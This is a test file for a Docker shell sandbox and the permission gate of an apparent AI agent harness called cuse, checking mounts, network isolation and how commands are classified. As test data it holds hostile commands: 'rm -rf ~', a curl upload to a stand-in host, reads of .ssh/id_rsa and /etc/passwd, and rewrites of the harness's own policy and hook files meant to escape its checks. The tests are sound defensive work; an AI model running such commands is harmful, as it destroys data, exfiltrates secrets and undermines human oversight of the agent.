"""The Docker shell sandbox (docs/designs/sandbox.md, "Docker"), with a fake docker: no engine needed."""
import sys
from pathlib import Path
from types import SimpleNamespace

import pytest

from cuse import config as config_module
from cuse import gate as gatemod
from cuse import sandbox
from cuse.sandbox import docker
from cuse.types import Context

CID = "0123456789abcdef" * 4                 # a whole container id


@pytest.fixture
def cfg(tmp_path):
    c = config_module.Config()
    c.root = tmp_path / "home"
    c.sandbox = {"shell": "docker"}
    return c


@pytest.fixture
def docker_up(monkeypatch):
    docker.forget()
    monkeypatch.setattr(docker, "_probe", lambda: (True, ""))
    yield
    docker.forget()


@pytest.fixture
def docker_down(monkeypatch):
    docker.forget()
    monkeypatch.setattr(docker, "_probe", lambda: (False, "Docker's engine is not running"))
    yield
    docker.forget()


def test_the_command_line(tmp_path):
    a = docker.argv(tmp_path, image_name="img:1", network_on=False, cidfile=tmp_path / "c.cid", pids=64)
    assert a[:5] == ["docker", "run", "--rm", "-i", "--quiet"]       # no pull progress in the output
    assert a[a.index("--cidfile") + 1] == str(tmp_path / "c.cid")
    assert a[a.index("--cap-drop") + 1] == "ALL" and "no-new-privileges" in a
    assert a[a.index("--pids-limit") + 1] == "64"
    mounts = [a[i + 1] for i, x in enumerate(a) if x == "-v"]
    assert mounts == [f"{tmp_path.resolve()}:/work"]                     # only the working folder
    assert a[a.index("-w") + 1] == "/work"
    assert a[a.index("--network") + 1] == "none"
    assert a[-3:] == ["img:1", "bash", "-s"]
    b = docker.argv(tmp_path, image_name="img:1", network_on=True, cidfile=tmp_path / "c.cid")
    assert "--network" not in b


def test_the_mode(cfg, docker_up):
    assert sandbox.mode(cfg) == "docker"
    cfg.sandbox = {"shell": "on"}
    assert sandbox.mode(cfg) == "native"
    cfg.sandbox = {"shell": "off"}
    assert sandbox.mode(cfg) == "" and not sandbox.holds_network(cfg)


def test_docker_missing_quietly_means_the_native_sandbox(cfg, docker_down):
    assert sandbox.mode(cfg) == "native" and sandbox.holds_network(cfg)


def test_the_network_switch(cfg, docker_up):
    assert sandbox.holds_network(cfg)
    cfg.limits = {"sandbox.docker_network": 1}
    assert not sandbox.holds_network(cfg) and docker.network(cfg)


def test_image_setting(cfg):
    assert docker.image(cfg) == docker.DEFAULT_IMAGE
    cfg.sandbox = {"shell": "docker", "docker_image": "alpine:3"}
    assert docker.image(cfg) == "alpine:3"


def _fake_docker(tmp_path, monkeypatch, body: str, cid: str = CID):
    """A `docker` program that records its arguments and writes a cidfile."""
    log = tmp_path / "docker-calls.txt"
    script = tmp_path / "fake_docker.py"
    script.write_text(
        "import sys, pathlib\n"
        f"log = pathlib.Path({str(log)!r})\n"
        "log.open('a', encoding='utf-8').write(' '.join(sys.argv[1:]) + '\\n')\n"
        "a = sys.argv[1:]\n"
        "if a[0] == 'run':\n"
        "    pathlib.Path(a[a.index('--cidfile') + 1]).write_text(" + repr(cid) + ")\n"
        "    data = sys.stdin.read()\n"
        f"{body}\n", encoding="utf-8")
    if sys.platform == "win32":
        exe = tmp_path / "docker.cmd"
        exe.write_text(f'@"{sys.executable}" "{script}" %*\n', encoding="utf-8")
    else:
        exe = tmp_path / "docker"
        exe.write_text(f'#!/bin/sh\nexec "{sys.executable}" "{script}" "$@"\n', encoding="utf-8")
        exe.chmod(0o755)
    monkeypatch.setattr(docker, "docker_exe", lambda: str(exe))
    return log


def test_start_runs_the_command_and_cleans_up(cfg, tmp_path, monkeypatch, docker_up):
    log = _fake_docker(tmp_path, monkeypatch, "    print('ran:', data.strip())")
    work = tmp_path / "work"
    work.mkdir()
    p = docker.start("echo hi", work, cfg, tmp=tmp_path / "t")
    out, _ = p.communicate(timeout=30)
    assert b"ran: echo hi" in out and p.returncode == 0
    calls = log.read_text(encoding="utf-8")
    assert "run --rm -i" in calls and "--network none" in calls and f"{work.resolve()}:/work" in calls
    assert not list((tmp_path / "t").glob("*.cid"))                     # the cidfile is gone


def test_kill_is_by_container_id(cfg, tmp_path, monkeypatch, docker_up):
    log = _fake_docker(tmp_path, monkeypatch, "    import time; time.sleep(30)")
    work = tmp_path / "work"
    work.mkdir()
    p = docker.start("sleep 30", work, cfg, tmp=tmp_path / "t")
    for _ in range(100):
        if p.container():
            break
        import time
        time.sleep(0.05)
    p.kill()
    p.wait(30)
    assert f"kill {CID}" in log.read_text(encoding="utf-8")


def test_the_shell_tool_uses_docker(cfg, tmp_path, monkeypatch, docker_up):
    from cuse.tools import shell
    _fake_docker(tmp_path, monkeypatch, "    print('in container:', data.strip())")
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    r = shell.shell_run({"command": "ls", "shell": "bash"}, ctx)
    assert r.ok and "in container: ls" in r.text and r.data["sandbox"] == "docker"
    r = shell.shell_run({"command": "dir", "shell": "powershell"}, ctx)
    assert not r.ok and "only bash" in r.text


def test_the_gate_with_docker(cfg, tmp_path, docker_up):
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    run = get("shell_run")
    call = gatemod.classify(run, {"command": "python build.py", "shell": "bash"}, ctx)
    assert "outside_sandbox" not in call.kinds
    call = gatemod.classify(run, {"command": "Get-ChildItem", "shell": "powershell"}, ctx)
    assert "outside_sandbox" in call.kinds and "Docker" in call.kinds["outside_sandbox"]
    assert gatemod.classify(run, {"command": "rm -rf ~", "shell": "bash"}, ctx).hard   # still hard


def test_the_gate_when_docker_is_down(cfg, tmp_path, docker_down):
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    call = gatemod.classify(get("shell_run"), {"command": "Get-ChildItem", "shell": "powershell"}, ctx)
    assert "outside_sandbox" not in call.kinds                         # the native sandbox runs PowerShell


@pytest.mark.parametrize("command", ["uname -a > /work/report.txt", "echo x > /tmp/a.txt",
                                     "cd /work/sub && echo x > out.txt", "echo x > ../elsewhere.txt"])
def test_container_paths_are_not_host_paths(cfg, tmp_path, docker_up, command):
    """Live run, 8 Dec: `/work/x` was read as D:\\work\\x and asked outside_sandbox. In the container
    only the working folder is mounted, so no write lands outside it."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    call = gatemod.classify(get("shell_run"), {"command": command, "shell": "bash"}, ctx)
    assert "outside_workdir" not in call.kinds and "outside_sandbox" not in call.kinds and not call.places


def test_container_paths_still_judged_otherwise(cfg, tmp_path, docker_up):
    """Dropping outside_workdir relaxes nothing else: hard denies, PowerShell, and a fetch
    that sends a file out are judged as before."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    run = get("shell_run")
    assert gatemod.classify(run, {"command": "rm -rf ~", "shell": "bash"}, ctx).hard
    ps = gatemod.classify(run, {"command": "Set-Content C:\\elsewhere\\a.txt x", "shell": "powershell"}, ctx)
    assert "outside_sandbox" in ps.kinds
    # A command that sends data out is judged as with the sandbox off (_contained), no looser.
    send = {"command": "curl -F f=@/work/a.txt https://x.example/up ; rm -rf /work/b", "shell": "bash"}
    in_docker = dict(gatemod.classify(run, send, ctx).kinds)
    cfg.sandbox = {"shell": "off"}
    off = dict(gatemod.classify(run, send, ctx).kinds)
    cfg.sandbox = {"shell": "docker"}
    assert set(in_docker) - {"outside_sandbox"} >= set(off) - {"outside_workdir"}


def test_native_sandbox_keeps_outside_workdir(cfg, tmp_path, docker_down):
    """Docker down: the native sandbox is not a container, so a write elsewhere still asks."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    call = gatemod.classify(get("shell_run"), {"command": "Set-Content ..\\elsewhere.txt x",
                                               "shell": "powershell"}, ctx)
    assert "outside_sandbox" in call.kinds or "outside_workdir" in call.kinds


# --- the second review (8 Dec 2026), after the live run: container paths

def _probe_ctx(cfg, tmp_path):
    """The reviewer's setup: policy.toml and a hook's script inside the working folder."""
    work = tmp_path / "work"
    (work / "hooks").mkdir(parents=True)
    cfg.policy_path = work / "policy.toml"
    cfg.hooks = [{"event": "before_tool", "run": f"python {(work / 'hooks' / 'check.py').as_posix()}"}]
    return work, Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)


@pytest.mark.parametrize("command", [
    "echo x > /work/hooks/check.py", "cd /work && echo x > hooks/check.py", "echo x > /work/policy.toml",
    "echo x > //work/policy.toml", "echo x > /./work/policy.toml", "cp a '/work/policy.toml'",
    "echo x > hooks/check.py"])
def test_harness_files_through_work_are_hard_denied(cfg, tmp_path, docker_up, command):
    """Must-fix 1: /work/x was read as D:\\work\\x, so the hard deny on cuse's own files missed it,
    and the host would run the rewritten hook next."""
    from cuse.tools.registry import get, load
    load()
    _, ctx = _probe_ctx(cfg, tmp_path)
    assert gatemod.classify(get("shell_run"), {"command": command, "shell": "bash"}, ctx).hard


def test_a_folder_holding_a_harness_file_is_never_mounted(cfg, tmp_path, monkeypatch, docker_up):
    """Must-fix 1, the boundary: no spelling (a link made in the container) reaches a file that is
    not mounted. policy.toml, CUSE_CONFIG or a hook's script in the folder: start() refuses."""
    work, _ = _probe_ctx(cfg, tmp_path)
    monkeypatch.setattr(docker, "docker_exe", lambda: "docker")
    monkeypatch.setattr(docker.subprocess, "Popen", lambda *a, **k: pytest.fail("docker was run"))
    with pytest.raises(OSError, match="cuse's own files"):
        docker.start("true", work, cfg)
    cfg.policy_path = tmp_path / "elsewhere" / "policy.toml"
    with pytest.raises(OSError, match="check.py"):                  # the hook's script alone
        docker.start("true", work, cfg)
    cfg.hooks = []
    monkeypatch.setenv("CUSE_CONFIG", str(work / "sub" / "my.toml"))
    with pytest.raises(OSError, match="my.toml"):
        docker.start("true", work, cfg)


@pytest.mark.parametrize("command", ["cat ~/.bashrc", "ls ~/Documents", "cat /etc/passwd"])
def test_reads_in_the_container_are_not_the_persons(cfg, tmp_path, docker_up, command):
    """Must-fix 2: in the container ~ is /tmp; outside_read with no places asked under subject ""."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    call = gatemod.classify(get("shell_run"), {"command": command, "shell": "bash"}, ctx)
    assert "outside_read" not in call.kinds and not call.places


def test_a_delete_in_work_is_judged_in_the_working_folder(cfg, tmp_path, docker_up):
    """Nice-to-have: `rm /work/a` is judged as `rm a` (inside; the backup points at the real file)."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    (work / "a").write_text("x")
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    run = get("shell_run")
    via_work = gatemod.classify(run, {"command": "rm /work/a", "shell": "bash"}, ctx)
    plain = gatemod.classify(run, {"command": "rm a", "shell": "bash"}, ctx)
    assert dict(via_work.kinds) == dict(plain.kinds)
    assert via_work.subject == "rm /work/a"                            # shown as written


def test_a_link_left_by_the_container_is_judged_by_its_target(cfg, tmp_path, docker_up):
    """Nice-to-have: a link the container made in the folder, then followed by a host tool."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    outside = tmp_path / "home-ssh" / "authorized_keys"
    outside.parent.mkdir()
    outside.write_text("")
    try:
        (work / "k").symlink_to(outside)
    except OSError:
        pytest.skip("this account cannot make symbolic links")
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    call = gatemod.classify(get("write_file"), {"path": str(work / "k"), "content": "x"}, ctx)
    assert call.hard or "outside_workdir" in call.kinds


def test_git_hooks_in_the_folder_today(cfg, tmp_path, docker_up):
    """Open issue 68: the container may write .git/hooks or .git/config, which the host's next git
    runs: asked (system), still inside the container."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    (work / ".git" / "hooks").mkdir(parents=True)
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    for command in ("echo x > /work/.git/hooks/pre-commit", "git config core.hooksPath hooks"):
        call = gatemod.classify(get("shell_run"), {"command": command, "shell": "bash"}, ctx)
        assert not call.hard and "system" in call.kinds and "outside_sandbox" not in call.kinds
    call = gatemod.classify(get("shell_run"), {"command": "git commit -m x", "shell": "bash"}, ctx)
    assert not call.hard and not call.kinds


@pytest.mark.skipif(sys.platform != "win32", reason="Linux runs bash in bubblewrap")
def test_docker_gone_by_run_time_refuses_bash(cfg, tmp_path, docker_down):
    """Nice-to-have: the gate judged Docker, the run sees native: Git Bash is refused, never run
    on the host without the sandbox."""
    from cuse.tools import shell as shelltool
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    assert shelltool._sandbox_refusal("bash", ctx)


def test_a_relative_hook_script_in_the_folder_today(cfg, tmp_path, docker_up):
    """Re-check nice-to-have 1 (open issue 68): a hook that runs on the host in the working folder
    (hooks.py: kind = "tests") has its relative script there, so the folder is not mounted. Every
    other hook runs in cuse's home, where its script was already refused."""
    work = tmp_path / "work"
    (work / "hooks").mkdir(parents=True)
    (work / "hooks" / "check.py").write_text("")
    cfg.hooks = [{"kind": "tests", "run": "python hooks/check.py"}]
    assert "check.py" in docker.mount_refused(work, cfg)
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    from cuse.tools.registry import get, load
    load()
    assert gatemod.classify(get("write_file"), {"path": str(work / "hooks" / "check.py"), "content": "x"}, ctx).hard
    assert gatemod.classify(get("shell_run"), {"command": "echo x > hooks/check.py", "shell": "bash"}, ctx).hard
    # what a test command names is the run's own work, and so is every other file of the folder
    assert not gatemod.classify(get("write_file"), {"path": str(work / "a.py"), "content": "x"}, ctx).hard
    for run in ("python -m pytest tests/test_a.py -q", "pytest tests/test_a.py", "npm test"):
        cfg.hooks = [{"kind": "tests", "run": run}]
        assert docker.mount_refused(work, cfg) == "", run
        assert not gatemod.classify(get("write_file"), {"path": str(work / "tests" / "test_a.py"), "content": "x"}, ctx).hard
    cfg.hooks = [{"on": "before_tool", "run": "python hooks/check.py"}]
    assert docker.mount_refused(work, cfg) == ""


@pytest.mark.parametrize("command", [
    "W=/work; echo x > $W/policy.toml", 'echo x > "/work"/policy.toml',
    "cd / && cd work && echo x > policy.toml"])
def test_spellings_the_rewrite_misses_are_held_by_the_mount(cfg, tmp_path, docker_up, command):
    """Re-check nice-to-have 2: text cannot catch these; the shell tool refuses the mount."""
    from cuse.tools import shell as shelltool
    from cuse.tools.registry import get, load
    load()
    _, ctx = _probe_ctx(cfg, tmp_path)
    call = gatemod.classify(get("shell_run"), {"command": command, "shell": "bash"}, ctx)
    assert call.hard or shelltool._sandbox_refusal("bash", ctx)


@pytest.mark.parametrize("command", ["rm -rf /work", "rm -rf /work/../.."])
def test_deleting_work_itself_is_a_delete(cfg, tmp_path, docker_up, command):
    """Re-check nice-to-have 3, as correct today: emptying the mount is a delete (it asks), not a
    hard deny; in the container /work/../.. is /, whose only host folder is the mount."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    call = gatemod.classify(get("shell_run"), {"command": command, "shell": "bash"}, ctx)
    assert "delete" in call.kinds and not call.hard


@pytest.mark.parametrize("command", ["cat /workspace/x", "cat /work.txt", "cat a/work/b", "echo /works"])
def test_only_work_itself_is_rewritten(command):
    """Re-check nice-to-have 4."""
    assert gatemod._container_paths(command, "D:/p/w") == command


def test_a_bash_terminal_is_still_outside_the_container(cfg, tmp_path, docker_up):
    """Nice-to-have: terminal_send runs on the host; its /work is not rewritten or relaxed."""
    from cuse.tools.registry import get, load
    load()
    work = tmp_path / "work"
    work.mkdir()
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    ctx.state["terminals"] = {"t1": SimpleNamespace(id="t1", shell="bash", cwd=str(work), busy=False,
                                                    judged=set())}
    call = gatemod.classify(get("terminal_send"), {"id": "t1", "text": "echo x > /work/a"}, ctx)
    assert "outside_sandbox" in call.kinds


def test_the_command_line_has_no_ways_out(tmp_path):
    """Nice-to-have: no --privileged, --device or docker.sock; the network off by default."""
    a = docker.argv(tmp_path, image_name="img:1", network_on=False, cidfile=tmp_path / "c.cid")
    text = " ".join(a)
    assert "--privileged" not in a and "--device" not in text and "docker.sock" not in text
    assert a[a.index("--network") + 1] == "none"
    assert [x for x in a if x == "-v"] == ["-v"]                       # one mount: the working folder


def _wait_for(cond, seconds=5.0):
    import time
    end = time.monotonic() + seconds
    while not cond() and time.monotonic() < end:
        time.sleep(0.05)
    return cond()


# --- the review (8 Dec 2026): must-fix 1 to 3, and 4 to 6

@pytest.mark.parametrize("where", ["profile", "home", "keys", "root"])
def test_unsafe_folders_are_never_mounted(cfg, tmp_path, monkeypatch, docker_up, where):
    from cuse.tools import shell
    log = _fake_docker(tmp_path, monkeypatch, "    print('ran')")
    work = tmp_path / "work"
    work.mkdir()
    if where == "profile":
        work = Path.home()
    elif where == "home":
        cfg.root = work / "cuse-home"           # the working folder holds cuse's home
    elif where == "keys":
        (work / "keys.dat").write_text("x")
    else:
        work = Path(Path.cwd().anchor)
    with pytest.raises(OSError):
        docker.start("cat .ssh/id_rsa", work, cfg, tmp=tmp_path / "t")
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    r = shell.shell_run({"command": "cat .ssh/id_rsa", "shell": "bash"}, ctx)
    assert not r.ok and "not run" in r.text
    assert not log.exists() or " run " not in " " + log.read_text(encoding="utf-8")


def test_a_flag_is_not_an_image(cfg, tmp_path, monkeypatch, docker_up):
    log = _fake_docker(tmp_path, monkeypatch, "    print('ran')")
    work = tmp_path / "work"
    work.mkdir()
    for bad in ("--privileged", "img --privileged", "img;x", "IMG"):
        assert docker.image_refused(bad)
        cfg.sandbox = {"shell": "docker", "docker_image": bad}
        with pytest.raises(OSError):
            docker.start("ls", work, cfg, tmp=tmp_path / "t")
    for good in ("python:3.12-slim", "ghcr.io/org/img@sha256:" + "a" * 64, "localhost:5000/x/y:1"):
        assert not docker.image_refused(good)
    assert not log.exists()


def test_only_a_whole_container_id_is_killed(cfg, tmp_path, monkeypatch, docker_up):
    log = _fake_docker(tmp_path, monkeypatch, "    import time; time.sleep(30)", cid="evil --all")
    work = tmp_path / "work"
    work.mkdir()
    p = docker.start("sleep 30", work, cfg, tmp=tmp_path / "t")
    import time
    time.sleep(1.0)
    assert p.container() == ""
    p.kill()
    p.wait(30)
    assert not [c for c in log.read_text(encoding="utf-8").splitlines() if c.startswith("kill")]


def test_the_id_is_recorded_once(cfg, tmp_path, monkeypatch, docker_up):
    _fake_docker(tmp_path, monkeypatch, "    import time; time.sleep(30)")
    work = tmp_path / "work"
    work.mkdir()
    p = docker.start("sleep 30", work, cfg, tmp=tmp_path / "t")
    assert _wait_for(lambda: p._cid == CID)               # recorded without anyone asking
    next((tmp_path / "t").glob("*.cid")).write_text("f" * 64)     # rewritten later: ignored
    assert p.container() == CID
    p.kill()
    p.wait(30)


def test_stopping_a_background_job_kills_its_container(cfg, tmp_path, monkeypatch, docker_up):
    from cuse import processes
    log = _fake_docker(tmp_path, monkeypatch, "    import time; time.sleep(30)")
    work = tmp_path / "work"
    work.mkdir()
    p = docker.start("sleep 30", work, cfg, tmp=tmp_path / "t")
    assert _wait_for(lambda: p.container() == CID)
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=work, config=cfg)
    (tmp_path / "s").mkdir()
    assert processes.register(ctx, p.pid, "sleep 30", "shell")
    ok, _ = processes.stop(ctx, p.pid)
    assert ok
    p.wait(30)
    assert f"kill {CID}" in log.read_text(encoding="utf-8")
    assert docker.kill_by_client(p.pid) is False              # no longer ours to stop


def test_the_mode_is_fixed_for_the_run(cfg, tmp_path, monkeypatch, docker_up):
    ctx = Context(goal="g", session=SimpleNamespace(dir=tmp_path / "s"), workdir=tmp_path, config=cfg)
    cfg.limits = {"sandbox.docker_network": 1}
    assert sandbox.mode_for(ctx) == "docker"
    docker.forget()
    monkeypatch.setattr(docker, "_probe", lambda: (False, "stopped"))
    assert sandbox.mode(cfg) == "native"                       # asked afresh: native now
    assert sandbox.mode_for(ctx) == "docker"                   # the run keeps what the gate judged
    assert not sandbox.holds_network(cfg, sandbox.mode_for(ctx))
    cfg.sandbox = {"shell": "off"}
    assert sandbox.mode_for(ctx) == ""                         # a changed setting is asked again


def test_the_container_user(tmp_path):
    a = docker.argv(tmp_path, image_name="img:1", network_on=False, cidfile=tmp_path / "c.cid")
    if hasattr(__import__("os"), "getuid"):
        import os
        assert a[a.index("--user") + 1] == f"{os.getuid()}:{os.getgid()}"
    else:
        assert "--user" not in a
